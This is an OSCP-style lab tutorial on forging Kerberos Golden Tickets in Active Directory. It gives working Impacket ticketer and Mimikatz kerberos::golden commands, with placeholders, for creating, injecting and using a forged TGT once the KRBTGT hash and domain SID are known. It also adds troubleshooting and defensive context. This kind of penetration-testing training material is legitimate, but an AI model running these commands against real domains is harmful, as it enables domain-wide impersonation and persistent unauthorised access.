# Golden Ticket

## Objective

Understand how a forged Ticket-Granting Ticket (TGT) can be created when the domain's KRBTGT account secret is known.

A Golden Ticket is an advanced, high-privilege technique. It is not a normal first-stage attack and cannot be performed with an ordinary user's password.

## 1. How it works

The KRBTGT account is the domain account used by the KDC to protect Kerberos TGTs.

A Golden Ticket is a forged TGT created using the KRBTGT account's key material. Because it is a TGT, it can be presented to the KDC to request service tickets.

Compare the ticket types:

| Ticket | What it is | Key required |
|---|---|---|
| TGT | Ticket-Granting Ticket used to request service tickets | KRBTGT account secret |
| TGS | Service ticket for one SPN/service | Relevant service account key |
| Golden Ticket | Forged TGT | KRBTGT account secret |
| Silver Ticket | Forged service ticket | Relevant service account key |

A Golden Ticket does not directly open every service. The resulting identity and authorization data still matter, and a service can deny access.

## 2. Prerequisites

- KRBTGT account NT hash or supported AES key.
- Confirmed domain FQDN.
- Domain SID.
- A ticket identity and suitable authorization data for the lab objective.
- A Domain Controller/KDC and target service reachable when using the ticket.

Obtaining the KRBTGT key normally requires highly privileged access, such as control of a Domain Controller or directory replication privileges. A regular domain user cannot simply request the KRBTGT secret through normal Kerberos authentication.

## 3. Collect domain details

### Windows, PowerShell

With the ActiveDirectory module:

~~~powershell
# Display the current domain DNS name and SID.
Get-ADDomain | Select-Object DNSRoot, DomainSID
~~~

### Windows, CMD.exe

~~~cmd
REM Display the SID of the current domain user.
whoami /user
~~~

For a domain account, the portion of the user SID before the final RID is the domain SID. This is a practical clue, not a direct domain query; a local account produces a local machine SID.

Do not confuse the KRBTGT account secret with the password or hash of a Domain Admin user. They are different secrets.

## 4. Create a Golden Ticket with Impacket

Impacket's ticketer can create a TGT using the KRBTGT key and domain information.

**Kali / Linux**

~~~bash
# Create a forged TGT using the KRBTGT NT hash and the domain SID.
impacket-ticketer -nthash __KRBTGT_NT_HASH__ -domain-sid __DOMAIN_SID__ -domain __DOMAIN_FQDN__ __TICKET_USER__
~~~

The tool commonly saves the ticket as TICKET_USER.ccache.

~~~bash
# Point Kerberos-aware tools at the generated TGT cache.
export KRB5CCNAME=__TICKET_CACHE__

# Inspect the ticket cache.
klist

# Use the TGT to authenticate to an in-scope SMB service.
impacket-smbclient '__DOMAIN_FQDN__/__TICKET_USER__@__TARGET_HOST__' -k -no-pass
~~~

### Command breakdown

| Part | Type | Meaning |
|---|---|---|
| impacket-ticketer | Tool | Creates forged Kerberos tickets |
| -nthash | Flag | Supplies the KRBTGT NT hash |
| -domain-sid | Flag | Supplies the domain SID |
| -domain | Flag | Supplies the domain DNS name |
| __TICKET_USER__ | Argument | Identity name represented in the ticket |
| KRB5CCNAME | Environment variable | Selects the generated credential cache |
| -k | Flag | Uses Kerberos authentication |
| -no-pass | Flag | Does not prompt for a password |

Where an AES key is available and accepted by the environment, Impacket also supports an AES-key option. Match the key type and encryption type to the target domain.

## 5. Windows alternative: Mimikatz

Mimikatz can create and inject a Golden Ticket into the current logon session.

**PowerShell**

~~~powershell
# Create and inject a Golden Ticket using the KRBTGT key.
.\mimikatz.exe "kerberos::golden /user:__TICKET_USER__ /domain:__DOMAIN_FQDN__ /sid:__DOMAIN_SID__ /krbtgt:__KRBTGT_NT_HASH__ /ptt" "exit"
~~~

**CMD.exe**

~~~cmd
REM Create and inject a Golden Ticket using the KRBTGT key.
mimikatz.exe "kerberos::golden /user:__TICKET_USER__ /domain:__DOMAIN_FQDN__ /sid:__DOMAIN_SID__ /krbtgt:__KRBTGT_NT_HASH__ /ptt" "exit"
~~~

Verify the ticket from either shell:

~~~cmd
REM Display Kerberos tickets in the current logon session.
klist
~~~

The Mimikatz kerberos::golden command is used for both Golden and Silver Ticket creation. The key argument and whether the target/service options are supplied determine which kind of ticket is being built.

## 6. Understand the result and limitations

A TGT can be used to request service tickets from the KDC. It does not itself prove that a chosen service will grant access.

The result depends on:
- Correct KRBTGT key.
- Correct domain DNS name and SID.
- Ticket time validity.
- Ticket encryption type accepted by the domain.
- Identity and group information in the ticket's authorization data.
- Service-side checks and domain policy.

A forged ticket is not a replacement for understanding the domain's authorization model.

## 7. Troubleshooting

| Symptom | Checks |
|---|---|
| KDC rejects the ticket | Verify KRBTGT key, domain SID, realm, ticket times and encryption type |
| TGT visible but service access denied | Request the correct service ticket and inspect authorization requirements |
| Service principal errors | Confirm DNS name and target service SPN |
| Ticket not visible on Windows | Check the logon session and confirm injection succeeded |
| Ticket cache not found on Linux | Check KRB5CCNAME and the generated cache path |

## 8. Operational and defensive context

A Golden Ticket indicates that the KRBTGT secret has been compromised, which is a serious domain-level security event. In a real incident, response requires a coordinated KRBTGT password reset procedure and investigation of Domain Controller compromise. Do not attempt password resets or domain-wide remediation in an assessment unless it is explicitly authorised.

## OSCP notes

Treat Golden Ticket as an advanced recognition topic with exceptional prerequisites. For ordinary footholds, prioritise evidence-backed enumeration, credential recovery, AS-REP Roasting, Kerberoasting and practical lateral movement.

The essential distinction is: Golden Ticket uses the KRBTGT secret to forge a TGT; Silver Ticket uses a service-account secret to forge one service ticket.

## References

- [Impacket - ticketer.py](https://github.com/fortra/impacket/blob/master/examples/ticketer.py)
- [Mimikatz](https://github.com/gentilkiwi/mimikatz)
- [MITRE ATT&CK - Golden Ticket](https://attack.mitre.org/techniques/T1558/001/)
- [Microsoft - Kerberos authentication overview](https://learn.microsoft.com/en-us/windows-server/security/kerberos/kerberos-authentication-overview)
